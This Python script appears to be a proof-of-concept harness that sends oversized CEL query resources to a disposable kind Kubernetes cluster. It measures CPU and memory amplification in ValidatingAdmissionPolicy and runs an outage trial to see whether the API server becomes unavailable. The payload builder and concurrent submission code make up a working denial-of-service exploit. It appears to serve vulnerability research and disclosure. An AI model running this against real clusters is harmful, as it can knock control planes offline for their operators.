#!/usr/bin/env python3
"""Run bounded paired live VAP tests against a disposable kind API server."""
import argparse, concurrent.futures, csv, json, math, re, subprocess, threading, time
from pathlib import Path

PREFIX = "https://example.test/?k="
EXPECTED = "PoC: all requiredQueryKeys were present; admission denied after the comprehension completed."
METRICS = ("process_cpu_seconds_total", "process_resident_memory_bytes", "go_memstats_alloc_bytes_total", "go_memstats_mallocs_total", "go_memstats_heap_alloc_bytes", "go_memstats_heap_inuse_bytes", "go_goroutines", "go_memstats_num_gc")

def cmd(args, timeout=30):
    return subprocess.run(args, capture_output=True, text=True, timeout=timeout, check=False)

def snapshot():
    p = cmd(["kubectl", "get", "--raw", "/metrics", "--request-timeout=20s"], 25)
    if p.returncode:
        return {"error": (p.stderr or p.stdout).strip()}
    wanted, out = set(METRICS), {}
    for line in p.stdout.splitlines():
        if not line or line.startswith("#"): continue
        name = line.split("{", 1)[0].split(None, 1)[0]
        if name in wanted:
            try: out[name] = float(line.rsplit(None, 1)[1])
            except (ValueError, IndexError): pass
    return out

def one_probe(path):
    start = time.perf_counter()
    try:
        if path == "server-side-create":
            name = "cp-probe-" + str(time.time_ns())
            p = cmd(["kubectl", "create", "configmap", name, "-n", "default", "--from-literal=probe=1", "--dry-run=server", "-o", "name", "--request-timeout=5s"], 7)
        else:
            p = cmd(["kubectl", "get", "--raw", path, "--request-timeout=5s"], 7)
        return {"path": path, "ms": round((time.perf_counter()-start)*1000, 3), "ok": p.returncode == 0, "out": (p.stdout or p.stderr).strip()[:100]}
    except subprocess.TimeoutExpired:
        return {"path": path, "ms": round((time.perf_counter()-start)*1000, 3), "ok": False, "out": "timeout"}

def docker_cpu():
    p = cmd(["docker", "stats", "--no-stream", "--format", "{{.CPUPerc}}|{{.MemUsage}}", "celgetquery-control-plane"], 8)
    m = re.match(r"\s*([0-9.]+)%\|(.+)", p.stdout.strip()) if p.returncode == 0 else None
    return {"cpu_pct": float(m.group(1)), "memory": m.group(2)} if m else {"error": (p.stderr or p.stdout).strip()}

class Monitor:
    def __init__(self, full=True):
        self.stop = threading.Event(); self.samples = []; self.full = full; self.round = 0
        self.thread = threading.Thread(target=self.loop, daemon=True)
    def start(self): self.thread.start()
    def close(self): self.stop.set(); self.thread.join(timeout=15)
    def loop(self):
        while not self.stop.is_set():
            tick = time.perf_counter(); self.round += 1
            paths = ["/readyz", "/api/v1/namespaces/default"]
            if self.full: paths = ["/readyz", "/livez", "/api/v1/namespaces/default", "server-side-create"]
            with concurrent.futures.ThreadPoolExecutor(max_workers=len(paths)) as pool:
                probes = list(pool.map(one_probe, paths))
            for x in probes:
                x["unix"] = time.time(); x["round"] = self.round; self.samples.append(x)
            x = docker_cpu(); x["unix"] = time.time(); x["round"] = self.round
            self.samples.append({"path":"docker-stats", **x})
            self.stop.wait(max(0, 2.0-(time.perf_counter()-tick)))

def percentile(values, q):
    if not values: return None
    a = sorted(values); return round(a[max(0, min(len(a)-1, math.ceil(q*len(a))-1))], 3)

def payload(namespace, name, url_bytes, iterations, path):
    remain = url_bytes-len(PREFIX)
    if remain < 0 or remain % 3 or url_bytes > 2_500_000 or not (1 <= iterations <= 50_000):
        raise ValueError("payload bounds invalid")
    url = PREFIX + "%61"*(remain//3)
    obj = {"apiVersion":"example.com/v1", "kind":"CELQuery", "metadata":{"name":name,"namespace":namespace}, "spec":{"targetURL":url,"requiredQueryKeys":["k"]*iterations}}
    data = json.dumps(obj, separators=(",", ":")).encode()
    if len(data) > 3*1024*1024: raise ValueError("request exceeds 3 MiB")
    path.write_bytes(data)
    return {"name":name,"body_bytes":len(data),"url_bytes":len(url),"raw_query_bytes":len(url.split("?",1)[1]),"iterations":iterations}

def submit(path, name):
    t = time.perf_counter()
    try:
        p = cmd(["kubectl","create","-f",str(path),"--request-timeout=120s"], 1800)
        text = (p.stdout+"\n"+p.stderr).strip()
        created = p.returncode == 0 and "created" in p.stdout.lower()
        if created:
            ns = json.loads(path.read_text())["metadata"]["namespace"]
            cmd(["kubectl","delete","celquery",name,"-n",ns,"--ignore-not-found=true"],30)
        return {"name":name,"seconds":round(time.perf_counter()-t,3),"returncode":p.returncode,"denial_message_observed":EXPECTED in text,"cost_budget_error":("cost budget" in text.lower() or "actual cost limit" in text.lower()),"unexpectedly_created":created,"output":text[:2000]}
    except subprocess.TimeoutExpired:
        return {"name":name,"seconds":round(time.perf_counter()-t,3),"timeout":True}

def run_group(label, namespace, concurrency, url_bytes, iterations, outdir, result):
    request_dir=outdir/"requests"; request_dir.mkdir(parents=True,exist_ok=True)
    req=[]
    for i in range(concurrency):
        name=f"{label[:12]}-{i:02d}"; path=request_dir/f"{label}-{i:02d}.json"
        req.append((path,name,payload(namespace,name,url_bytes,iterations,path)))
    before=snapshot(); mon=Monitor(); mon.start(); started=time.perf_counter()
    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as pool:
            calls=[pool.submit(submit,p,n) for p,n,_ in req]
            requests=[f.result() for f in calls]
    finally:
        elapsed=round(time.perf_counter()-started,3); mon.close()
    after=snapshot(); deltas={}
    for key in METRICS:
        if key in before and key in after: deltas[key]=round(after[key]-before[key],6)
    probes={}
    for path in ("/readyz","/api/v1/namespaces/default"):
        ok=[x["ms"] for x in mon.samples if x.get("path")==path and x.get("ok")]
        probes[path]={"count":len(ok),"p50_ms":percentile(ok,.5),"p95_ms":percentile(ok,.95),"max_ms":round(max(ok),3) if ok else None,"failures":sum(1 for x in mon.samples if x.get("path")==path and not x.get("ok"))}
    cpus=[x["cpu_pct"] for x in mon.samples if x.get("path")=="docker-stats" and "cpu_pct" in x]
    result[label]={"concurrency":concurrency,"url_bytes":url_bytes,"iterations_per_request":iterations,"cumulative_raw_query_bytes":url_bytes*concurrency*iterations,"elapsed_seconds":elapsed,"requests":requests,"metrics_before":before,"metrics_after":after,"metric_deltas":deltas,"normal_api_probes":probes,"control_plane_container_cpu_pct_max":round(max(cpus),2) if cpus else None,"samples":mon.samples}
    print(json.dumps({"scenario":label,"elapsed_seconds":elapsed,"metric_deltas":deltas,"normal_api_probes":probes,"container_cpu_pct_max":result[label]["control_plane_container_cpu_pct_max"],"requests":requests},indent=2),flush=True)


def run_outage_trial(outdir, result):
    """Bounded overload test against this workflow's disposable, single-node kind cluster."""
    concurrency, iterations, url_bytes = 8, 50_000, 2_499_999
    request_dir = outdir / "outage-requests"; request_dir.mkdir(parents=True, exist_ok=True)
    req = []
    for i in range(concurrency):
        name = f"cpoutage-{i:02d}"; path = request_dir / f"{name}.json"
        req.append((path, name, payload("cel-query-scaled", name, url_bytes, iterations, path)))
    before = snapshot()
    mon = Monitor(full=True); mon.start(); started = time.perf_counter()
    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as pool:
            futures = [pool.submit(submit, p, n) for p, n, _ in req]
            requests = [f.result() for f in futures]
    finally:
        elapsed = round(time.perf_counter() - started, 3); mon.close()
    after = snapshot()
    by_round = {}
    required = {"/readyz", "/livez", "/api/v1/namespaces/default", "server-side-create"}
    for sample in mon.samples:
        if sample.get("path") in required:
            by_round.setdefault(sample["round"], {})[sample["path"]] = sample.get("ok", False)
    fully_unavailable_rounds = [r for r, state in by_round.items() if required.issubset(state) and not any(state.values())]
    longest, streak = 0, 0
    for r in sorted(by_round):
        state = by_round[r]
        if required.issubset(state) and not any(state.values()):
            streak += 1; longest = max(longest, streak)
        else:
            streak = 0
    probe_summary = {}
    for path in sorted(required):
        vals = [x["ms"] for x in mon.samples if x.get("path") == path and x.get("ok")]
        all_vals = [x for x in mon.samples if x.get("path") == path]
        probe_summary[path] = {
            "samples": len(all_vals), "successes": len(vals),
            "failures": len(all_vals) - len(vals),
            "p95_success_ms": percentile(vals, .95),
            "max_ms": max((x["ms"] for x in all_vals), default=None)
        }
    # Recovery is measured after the attack requests have all returned or timed out.
    recovery = []; consecutive = 0; recovery_start = time.perf_counter()
    for attempt in range(60):
        with concurrent.futures.ThreadPoolExecutor(max_workers=4) as pool:
            checks = list(pool.map(one_probe, sorted(required)))
        row = {"attempt": attempt + 1, "unix": time.time(), "probes": checks}
        recovery.append(row)
        if all(x["ok"] for x in checks):
            consecutive += 1
            if consecutive >= 3: break
        else:
            consecutive = 0
        time.sleep(2)
    result["outage_trial"] = {
        "scope": "disposable GitHub-hosted kind cluster; one kube-apiserver; not a multi-replica production control plane",
        "concurrency": concurrency, "iterations_per_request": iterations,
        "url_bytes": url_bytes, "cumulative_raw_query_bytes": url_bytes * concurrency * iterations,
        "elapsed_seconds": elapsed, "requests": requests,
        "metrics_before": before, "metrics_after": after,
        "probe_summary": probe_summary,
        "fully_unavailable_rounds": fully_unavailable_rounds,
        "longest_consecutive_fully_unavailable_rounds": longest,
        "strict_full_outage_observed": longest >= 3,
        "recovery_seconds_to_three_successful_rounds": round(time.perf_counter() - recovery_start, 3) if consecutive >= 3 else None,
        "recovery_samples": recovery,
        "samples": mon.samples
    }
    (outdir / "outage-trial.json").write_text(json.dumps(result["outage_trial"], indent=2))
    print(json.dumps({"scenario":"outage-trial","elapsed_seconds":elapsed,
        "probe_summary":probe_summary,"strict_full_outage_observed":longest >= 3,
        "requests":requests,"recovery_rounds":len(recovery),
        "recovered":consecutive >= 3}, indent=2), flush=True)

def main():
    ap=argparse.ArgumentParser(); ap.add_argument("--workdir",type=Path,required=True); ap.add_argument("--concurrency",type=int,default=4); a=ap.parse_args()
    if not 1 <= a.concurrency <= 4: raise SystemExit("concurrency must be 1..4")
    a.workdir.mkdir(parents=True,exist_ok=True)
    version=cmd(["kubectl","version","-o","json"])
    if version.returncode: print(version.stderr); return 2
    (a.workdir/"kubectl-version.json").write_text(version.stdout)
    status=cmd(["kubectl","get","validatingadmissionpolicy","cel-query-scaled","cel-query-baseline","-o","yaml"])
    (a.workdir/"policy-status.yaml").write_text(status.stdout+status.stderr)
    if status.returncode: print(status.stderr); return 2
    result={"server_version":json.loads(version.stdout).get("serverVersion",{}),"concurrency":a.concurrency}
    run_group("smoke-baseline","cel-query-baseline",1,65_535,10,a.workdir,result)
    run_group("smoke-scaled","cel-query-scaled",1,65_535,10,a.workdir,result)
    # The 50k live run exceeded the kube-apiserver request context timeout after
    # showing strong CPU/allocation amplification. Repeat at 5k to capture complete
    # admission denial responses while retaining the same 2.5 MB request URL.
    large_iterations = 5_000
    run_group("large-baseline","cel-query-baseline",a.concurrency,2_499_999,large_iterations,a.workdir,result)
    run_group("large-scaled","cel-query-scaled",a.concurrency,2_499_999,large_iterations,a.workdir,result)
    (a.workdir/"live-results.json").write_text(json.dumps(result,indent=2))
    with (a.workdir/"live-summary.csv").open("w",newline="") as f:
        w=csv.writer(f); w.writerow(["scenario","elapsed_seconds","process_cpu_delta_s","alloc_delta_bytes","heap_alloc_after_bytes","readyz_p95_ms","api_get_p95_ms","readyz_failures","api_get_failures","container_cpu_pct_max"])
        for label in ("smoke-baseline","smoke-scaled","large-baseline","large-scaled"):
            x=result[label]; d=x["metric_deltas"]; p=x["normal_api_probes"]
            w.writerow([label,x["elapsed_seconds"],d.get("process_cpu_seconds_total"),d.get("go_memstats_alloc_bytes_total"),x["metrics_after"].get("go_memstats_heap_alloc_bytes"),p["/readyz"]["p95_ms"],p["/api/v1/namespaces/default"]["p95_ms"],p["/readyz"]["failures"],p["/api/v1/namespaces/default"]["failures"],x["control_plane_container_cpu_pct_max"]])
    ok=all(all(r.get("denial_message_observed") for r in result[k]["requests"]) for k in ("smoke-baseline","smoke-scaled","large-baseline","large-scaled"))
    # Escalate only inside the disposable CI cluster. A failure to achieve total
    # outage is a valid negative result and does not invalidate the original PoC.
    run_outage_trial(a.workdir, result)
    (a.workdir/"live-results.json").write_text(json.dumps(result,indent=2))
    print("LIVE_RESULTS="+str(a.workdir/"live-results.json"),flush=True)
    return 0 if ok else 3

if __name__=="__main__": raise SystemExit(main())
